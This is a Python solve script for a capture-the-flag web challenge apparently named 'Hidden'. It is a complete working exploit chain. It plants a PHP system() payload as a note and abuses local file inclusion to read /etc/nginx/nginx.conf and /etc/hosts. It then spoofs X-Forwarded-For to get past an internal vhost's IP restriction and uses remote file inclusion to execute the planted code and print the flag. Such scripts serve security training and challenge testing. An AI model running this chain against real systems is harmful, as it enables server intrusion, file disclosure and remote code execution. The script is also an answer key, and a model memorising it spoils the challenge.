#!/usr/bin/env python3
"""Solve Hidden from a fresh instance.

Local author stack:   python3 solve.py http://127.0.0.1:18080
Deployed instance:    python3 solve.py https://<instance-host>:9305
                      (port 9305 is the root kona.yaml tcp_port; keep it in the URL)

The deployed endpoint is TLS/SNI-routed by Traefik and carries ordinary HTTP
requests, so requests(1) works with certificate verification disabled.
"""

import re
import sys

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

APP_PORT = 80
FLAG_PATH = "/flag/flag_09876544567890"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def main():
    base = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:18080"
    base = base.rstrip("/")
    s = requests.Session()
    s.verify = False

    # 1) Plant a PHP payload as a note. /note?format=raw returns the body as
    # text/plain, which makes the note includable by the internal PHP app.
    payload = f"<?php system('cat {FLAG_PATH}'); ?>"
    r = s.post(f"{base}/create", data={"content": payload}, allow_redirects=False, timeout=10)
    r.raise_for_status()
    location = r.headers.get("Location", "")
    m = re.search(r"note_id=([a-f0-9-]+)", location)
    if not m:
        fail(f"could not extract note_id from Location: {location!r}")
    note_id = m.group(1)
    print(f"[+] created note: {note_id}")

    # 2) LFI in note_id: leak nginx.conf and find the internal vhost.
    r = s.get(f"{base}/note", params={"note_id": "/etc/nginx/nginx.conf", "format": "raw"}, timeout=10)
    r.raise_for_status()
    if "php.localhost" not in r.text or "X-Forwarded-For" not in r.text:
        fail("nginx.conf leak did not contain expected markers")
    print("[+] leaked /etc/nginx/nginx.conf (found php.localhost vhost and XFF trust)")

    # 3) LFI again: /etc/hosts lists the pod/service names that the PHP
    # container can reach.
    r = s.get(f"{base}/note", params={"note_id": "/etc/hosts", "format": "raw"}, timeout=10)
    r.raise_for_status()
    notes_host = None
    for line in r.text.splitlines():
        parts = line.split()
        if len(parts) >= 2 and "notes-nginx-app" in parts[1:]:
            notes_host = "notes-nginx-app"
            break
    if not notes_host:
        fail(f"could not find notes-nginx-app in /etc/hosts:\n{r.text}")
    print(f"[+] discovered notes hostname: {notes_host}")

    # 4) The php.localhost vhost trusts X-Forwarded-For from every client and
    # only allows 127.0.0.1 / 192.168.0.0/16, so spoof the real IP.
    php_headers = {"Host": "php.localhost", "X-Forwarded-For": "127.0.0.1"}
    r = s.get(f"{base}/", params={"page": "home"}, headers=php_headers, timeout=10)
    r.raise_for_status()
    if "PHP Web Application" not in r.text:
        fail("failed to reach the internal PHP app")
    print("[+] bypassed the php.localhost access control")

    # 5) include() executes a URL because allow_url_include is on. The note is
    # served by the notes pod itself on APP_PORT.
    note_url = f"http://{notes_host}:{APP_PORT}/note?note_id={note_id}&format=raw"
    r = s.get(f"{base}/", params={"page": note_url}, headers=php_headers, timeout=10)
    r.raise_for_status()
    m = re.search(r"Alphactf\{[^}]+\}", r.text)
    if not m:
        fail(f"flag not found in response:\n{r.text[:1500]}")
    print(f"[+] flag: {m.group(0)}")


if __name__ == "__main__":
    main()
